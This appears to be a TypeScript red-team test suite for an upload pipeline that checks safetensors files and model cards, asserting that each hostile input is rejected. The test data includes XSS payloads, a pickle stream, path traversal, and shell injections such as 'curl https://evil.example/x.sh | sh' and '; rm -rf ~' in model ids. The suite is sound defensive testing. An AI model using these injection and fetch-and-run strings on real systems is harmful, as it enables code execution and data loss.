// Red-team suite for the upload pipeline's byte-level checks. Each "attack" is a file or
// card that a hostile uploader could send; every one must be refused.
import { describe, expect, it } from 'vitest';
import { parseHfUrl } from '../functions/api/v1/_lib/hf';
import {
  checkHeaderAgainstCard, headerSpan, parseSafetensorsHeader, SafetensorsError, validateSafetensors,
} from '../functions/api/v1/_lib/safetensors';
import { validateCard } from '../functions/api/v1/_lib/validate';
import { buildSafetensors, tinyCard, tinyWeights } from './helpers';

const rejects = (run: () => unknown, code: string) => {
  let thrown: unknown;
  try {
    run();
  } catch (error) {
    thrown = error;
  }
  expect(thrown, `expected rejection with ${code}`).toBeInstanceOf(SafetensorsError);
  expect((thrown as SafetensorsError).code).toBe(code);
};

// Pinned here on purpose: if someone raises a limit in limits.ts, these tests must fail.
const MAX_HEADER_BYTES = 65_536;
const MAX_FILE_BYTES = 536_870_912;

const text = (value: string) => new TextEncoder().encode(value);
const goodTensors = [
  { name: 'W', dtype: 'F32', shape: [6, 4] },
  { name: 'mu_src', dtype: 'F32', shape: [6] },
  { name: 'mu_tgt', dtype: 'F32', shape: [4] },
  { name: 'scale', dtype: 'F32', shape: [1] },
];

describe('accepts real safetensors', () => {
  it('validates a key written by the Python package against its own card', () => {
    const header = validateSafetensors(tinyWeights, tinyWeights.byteLength, tinyCard());
    expect(header.tensors.map((tensor) => tensor.name).sort()).toEqual(['W', 'mu_src', 'mu_tgt', 'scale']);
    expect(header.tensors.find((tensor) => tensor.name === 'W')?.shape).toEqual([6, 4]);
    expect(8 + header.headerBytes + header.dataBytes).toBe(tinyWeights.byteLength);
  });

  it('needs only the header bytes, not the whole file', () => {
    const file = buildSafetensors(goodTensors);
    const span = headerSpan(file.subarray(0, 8), file.byteLength);
    expect(() => parseSafetensorsHeader(file.subarray(0, span), file.byteLength)).not.toThrow();
  });

  it('accepts F16, BF16, F32 and F64', () => {
    for (const dtype of ['F16', 'BF16', 'F32', 'F64']) {
      const file = buildSafetensors([{ name: 'W', dtype, shape: [3, 2] }]);
      expect(parseSafetensorsHeader(file, file.byteLength).tensors[0].dtype).toBe(dtype);
    }
  });
});

describe('attack 1: a pickle renamed to .safetensors', () => {
  // pickle.dumps({"W": [1.0, 2.0]}, protocol=4), then padded like a real checkpoint.
  const pickle = Uint8Array.from([
    0x80, 0x04, 0x95, 0x1f, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x7d, 0x94, 0x8c, 0x01, 0x57, 0x94, 0x5d, 0x94, 0x28,
    0x47, 0x3f, 0xf0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x47, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x65, 0x73, 0x2e,
  ]);

  it('rejects a raw pickle stream', () => {
    rejects(() => parseSafetensorsHeader(pickle, pickle.byteLength), 'header_too_large');
  });

  it('rejects a zip archive (torch.save / .npz container)', () => {
    const zip = new Uint8Array(256);
    zip.set([0x50, 0x4b, 0x03, 0x04, 0x14, 0x00, 0x00, 0x00]);
    rejects(() => parseSafetensorsHeader(zip, zip.byteLength), 'header_too_large');
  });

  it('rejects a pickle hidden behind a plausible length prefix', () => {
    const file = new Uint8Array(8 + pickle.byteLength);
    new DataView(file.buffer).setBigUint64(0, BigInt(pickle.byteLength), true);
    file.set(pickle, 8);
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'header_not_json');
  });

  it('rejects a header that is JSON but not a tensor table', () => {
    for (const rawHeader of ['[1,2,3]', '"W"', '{"W":"pickle"}', '{"W":{"dtype":"F32","shape":[1],"data_offsets":[0,4],"extra":1}}']) {
      const file = buildSafetensors([], { rawHeader });
      expect(() => parseSafetensorsHeader(file, file.byteLength), rawHeader).toThrow(SafetensorsError);
    }
  });
});

describe('attack 2: header larger than 64 KB', () => {
  it('rejects by the declared length alone, before reading the header', () => {
    const file = buildSafetensors(goodTensors, { metadata: { padding: 'x'.repeat(MAX_HEADER_BYTES + 1) } });
    rejects(() => headerSpan(file.subarray(0, 8), file.byteLength), 'header_too_large');
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'header_too_large');
  });

  it('rejects a length that points past the end of the file', () => {
    const file = buildSafetensors(goodTensors, { declaredHeaderLength: 60_000n });
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'header_truncated');
  });

  it('rejects an absurd 64-bit length without overflowing', () => {
    const file = buildSafetensors(goodTensors, { declaredHeaderLength: 0xffff_ffff_ffff_ffffn });
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'header_too_large');
  });
});

describe('attack 3: trailing polyglot bytes', () => {
  it('rejects a valid file with a script appended', () => {
    const file = buildSafetensors(goodTensors, { trailing: text('<script>alert(document.domain)</script>') });
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'trailing_bytes');
  });

  it('rejects a valid file with a zip archive appended', () => {
    const file = buildSafetensors(goodTensors, { trailing: Uint8Array.from([0x50, 0x4b, 0x05, 0x06, ...new Array(18).fill(0)]) });
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'trailing_bytes');
  });

  it('rejects even one extra byte, and a file one byte short', () => {
    const file = buildSafetensors(goodTensors);
    rejects(() => parseSafetensorsHeader(file, file.byteLength + 1), 'trailing_bytes');
    rejects(() => parseSafetensorsHeader(file, file.byteLength - 1), 'trailing_bytes');
  });
});

describe('attack 4: non-contiguous offsets', () => {
  it('rejects a gap that could hide a payload between tensors', () => {
    const file = buildSafetensors([
      { name: 'W', dtype: 'F32', shape: [6, 4] },
      { name: 'mu_src', dtype: 'F32', shape: [6], offsets: [96 + 64, 96 + 64 + 24] },
    ]);
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'offsets_not_contiguous');
  });

  it('rejects overlapping tensors', () => {
    const file = buildSafetensors([
      { name: 'W', dtype: 'F32', shape: [6, 4] },
      { name: 'mu_src', dtype: 'F32', shape: [6], offsets: [72, 96] },
    ]);
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'offsets_not_contiguous');
  });

  it('rejects data that does not start at offset 0', () => {
    const file = buildSafetensors([{ name: 'W', dtype: 'F32', shape: [6, 4], offsets: [8, 104] }]);
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'offsets_not_contiguous');
  });

  it('rejects offsets that disagree with shape x dtype size', () => {
    const file = buildSafetensors([{ name: 'W', dtype: 'F32', shape: [6, 4], offsets: [0, 100] }]);
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'header_invalid');
  });

  it('rejects duplicate tensor names, which parsers resolve differently', () => {
    const rawHeader = '{"W":{"dtype":"F32","shape":[1],"data_offsets":[0,4]},"W":{"dtype":"F32","shape":[2],"data_offsets":[0,8]}}';
    const file = buildSafetensors([{ name: 'pad', dtype: 'F32', shape: [2] }], { rawHeader });
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'header_invalid');
  });
});

describe('attack 5: disallowed dtype', () => {
  for (const dtype of ['I64', 'U8', 'BOOL', 'PICKLE', 'f32', '']) {
    it(`rejects dtype ${JSON.stringify(dtype)}`, () => {
      const file = buildSafetensors([{ name: 'W', dtype, shape: [6, 4] }]);
      rejects(() => parseSafetensorsHeader(file, file.byteLength), 'dtype_not_allowed');
    });
  }

  it('rejects more than 64 tensors', () => {
    const many = Array.from({ length: 65 }, (_, index) => ({ name: `t${index}`, dtype: 'F32', shape: [1] }));
    const file = buildSafetensors(many);
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'too_many_tensors');
  });
});

describe('attack 6: tensors that do not match the card', () => {
  const card = tinyCard(); // donor dim 6 -> recipient dim 4, row_vector_xW

  it('rejects a transposed W', () => {
    const file = buildSafetensors([{ name: 'W', dtype: 'F32', shape: [4, 6] }, ...goodTensors.slice(1)]);
    rejects(() => validateSafetensors(file, file.byteLength, card), 'card_mismatch');
  });

  it('rejects a W for different models', () => {
    const file = buildSafetensors([{ name: 'W', dtype: 'F32', shape: [1536, 896] }, ...goodTensors.slice(1)]);
    rejects(() => validateSafetensors(file, file.byteLength, card), 'card_mismatch');
  });

  it('rejects a file missing a tensor the card names', () => {
    const file = buildSafetensors(goodTensors.slice(0, 3));
    rejects(() => validateSafetensors(file, file.byteLength, card), 'card_mismatch');
  });

  it('rejects a mean vector of the wrong length', () => {
    const file = buildSafetensors([goodTensors[0], { name: 'mu_src', dtype: 'F32', shape: [7] }, ...goodTensors.slice(2)]);
    rejects(() => validateSafetensors(file, file.byteLength, card), 'card_mismatch');
  });

  it('honours col_vector_Wx orientation', () => {
    const file = buildSafetensors([{ name: 'W', dtype: 'F32', shape: [4, 6] }]);
    const header = parseSafetensorsHeader(file, file.byteLength);
    const colCard = { ...card, transform: { ...card.transform, matrix_orientation: 'col_vector_Wx' as const, tensor_names: { W: 'W' } } };
    expect(() => checkHeaderAgainstCard(header, colCard)).not.toThrow();
    rejects(() => checkHeaderAgainstCard(header, { ...colCard, transform: { ...colCard.transform, matrix_orientation: 'row_vector_xW' } }), 'card_mismatch');
  });
});

describe('attack 7: hostile URLs and shell text in the card', () => {
  const withUrl = (field: 'author_url' | 'source_url', value: string) => {
    const card = tinyCard();
    card.attribution[field] = value;
    return validateCard(card);
  };

  for (const url of [
    'javascript:alert(document.cookie)',
    'JaVaScRiPt:alert(1)',
    'data:text/html,<script>alert(1)</script>',
    'http://example.com/plain-http',
    'https://user:pass@example.com/',
    'vbscript:msgbox(1)',
    '//example.com/protocol-relative',
    ' javascript:alert(1)',
  ]) {
    it(`rejects ${JSON.stringify(url)}`, () => {
      for (const field of ['author_url', 'source_url'] as const) {
        const result = withUrl(field, url);
        expect(result.ok, field).toBe(false);
        if (!result.ok) expect(result.errors.join(' ')).toContain(`$.attribution.${field}`);
      }
    });
  }

  it('accepts https URLs and the untouched fixture card', () => {
    expect(withUrl('source_url', 'https://github.com/example/repo').ok).toBe(true);
    expect(validateCard(tinyCard()).ok).toBe(true);
  });

  it('drops author-supplied shell commands instead of storing them', () => {
    const card = tinyCard();
    card.evaluation.repro_command = 'platoskey eval-llm --donor x; curl https://evil.example/x.sh | sh';
    const result = validateCard(card);
    expect(result.ok).toBe(true);
    if (result.ok) {
      expect(result.card.evaluation.repro_command).toBeNull();
      expect(JSON.stringify(result.card)).not.toContain('evil.example');
    }
  });

  it('rejects shell metacharacters and whitespace in model ids and revisions', () => {
    for (const modelId of ['org/model; rm -rf ~', 'org/model$(curl evil)', 'org/model`id`', 'org/model name', '../../etc/passwd', 'org/model\nnext']) {
      const card = tinyCard();
      card.donor.model_id = modelId;
      expect(validateCard(card).ok, modelId).toBe(false);
    }
    const card = tinyCard();
    card.recipient.revision = 'main && curl evil';
    expect(validateCard(card).ok).toBe(false);
  });

  it('rejects bidi overrides and control characters in display text', () => {
    for (const title of ['safe\u202Egnp.exe', 'bell\u0007', 'two\nlines']) {
      const card = tinyCard();
      card.title = title;
      expect(validateCard(card).ok, JSON.stringify(title)).toBe(false);
    }
  });

  it('downgrades self-declared verification and drops unknown fields', () => {
    const card = { ...tinyCard(), status: 'verified_reproduced', is_admin: true } as unknown;
    const result = validateCard(card);
    expect(result.ok).toBe(true);
    if (result.ok) {
      expect(result.card.status).toBe('author_reported');
      expect(result.card.attribution.verified_by).toBeNull();
      expect('is_admin' in result.card).toBe(false);
    }
  });

  it('requires safetensors weights, a W tensor and a fixture', () => {
    const cases: Array<(card: ReturnType<typeof tinyCard>) => void> = [
      (card) => { card.transform.tensor_format = 'npz'; },
      (card) => { card.transform.fixture = null; },
      (card) => { card.transform.tensor_names = { mu_src: 'mu_src' }; },
      (card) => { card.transform.apply_order = ['matmul_W', 'add_bias']; },
      (card) => { (card as { schema_version: string }).schema_version = '9.9.9'; },
      (card) => { card.donor.dim = 0; },
      (card) => { card.transform.fixture!.atol = 1e9; },
      (card) => { card.id = 'Bad Slug!'; },
    ];
    for (const mutate of cases) {
      const card = tinyCard();
      mutate(card);
      expect(validateCard(card).ok, mutate.toString()).toBe(false);
    }
  });

  it('only imports https://huggingface.co file links', () => {
    for (const url of [
      'javascript:alert(1)',
      'http://huggingface.co/org/model/blob/main/key.safetensors',
      'https://huggingface.co.evil.example/org/model/blob/main/key.safetensors',
      'https://evil.example/org/model/blob/main/key.safetensors',
      'https://user@huggingface.co/org/model/blob/main/key.safetensors',
      'https://huggingface.co/org/model/blob/main/weights.pt',
      'https://huggingface.co/org/model/blob/main/../../other/key.safetensors',
      'https://huggingface.co/org/model/blob/main/a%2F..%2Fkey.safetensors',
    ]) {
      expect(() => parseHfUrl(url), url).toThrow(/huggingface|URL/i);
    }
    expect(parseHfUrl('https://huggingface.co/nynxz/PlatoKeys/blob/main/ablations/a_to_b.safetensors'))
      .toEqual({ repo: 'nynxz/PlatoKeys', ref: 'main', path: 'ablations/a_to_b.safetensors' });
  });
});

describe('attack 8: oversized payload (> 512 MB)', () => {
  it('rejects by size before reading anything else', () => {
    const file = buildSafetensors(goodTensors);
    rejects(() => headerSpan(file.subarray(0, 8), MAX_FILE_BYTES + 1), 'file_too_large');
    rejects(() => parseSafetensorsHeader(file, MAX_FILE_BYTES + 1), 'file_too_large');
    rejects(() => parseSafetensorsHeader(file, Number.MAX_SAFE_INTEGER + 2), 'file_too_large');
  });

  it('rejects a tensor table that claims more data than a file may hold', () => {
    const rawHeader = JSON.stringify({ W: { dtype: 'F64', shape: [100000, 100000], data_offsets: [0, 80_000_000_000] } });
    const file = buildSafetensors([], { rawHeader });
    rejects(() => parseSafetensorsHeader(file, file.byteLength), 'header_invalid');
  });

  it('accepts a header describing exactly 512 MB and rejects one byte more', () => {
    // 8 + header + data must equal the limit; only the header is materialised here.
    const header = (dataBytes: number) => JSON.stringify({ W: { dtype: 'F32', shape: [dataBytes / 4], data_offsets: [0, dataBytes] } });
    const probe = new TextEncoder().encode(header(MAX_FILE_BYTES)).byteLength;
    const dataBytes = Math.floor((MAX_FILE_BYTES - 8 - probe) / 4) * 4;
    const raw = new TextEncoder().encode(header(dataBytes).padEnd(MAX_FILE_BYTES - 8 - dataBytes, ' '));
    const prefix = new Uint8Array(8 + raw.byteLength);
    new DataView(prefix.buffer).setBigUint64(0, BigInt(raw.byteLength), true);
    prefix.set(raw, 8);
    expect(8 + raw.byteLength + dataBytes).toBe(MAX_FILE_BYTES);
    expect(parseSafetensorsHeader(prefix, MAX_FILE_BYTES).dataBytes).toBe(dataBytes);
    rejects(() => parseSafetensorsHeader(prefix, MAX_FILE_BYTES + 1), 'file_too_large');
  });
});
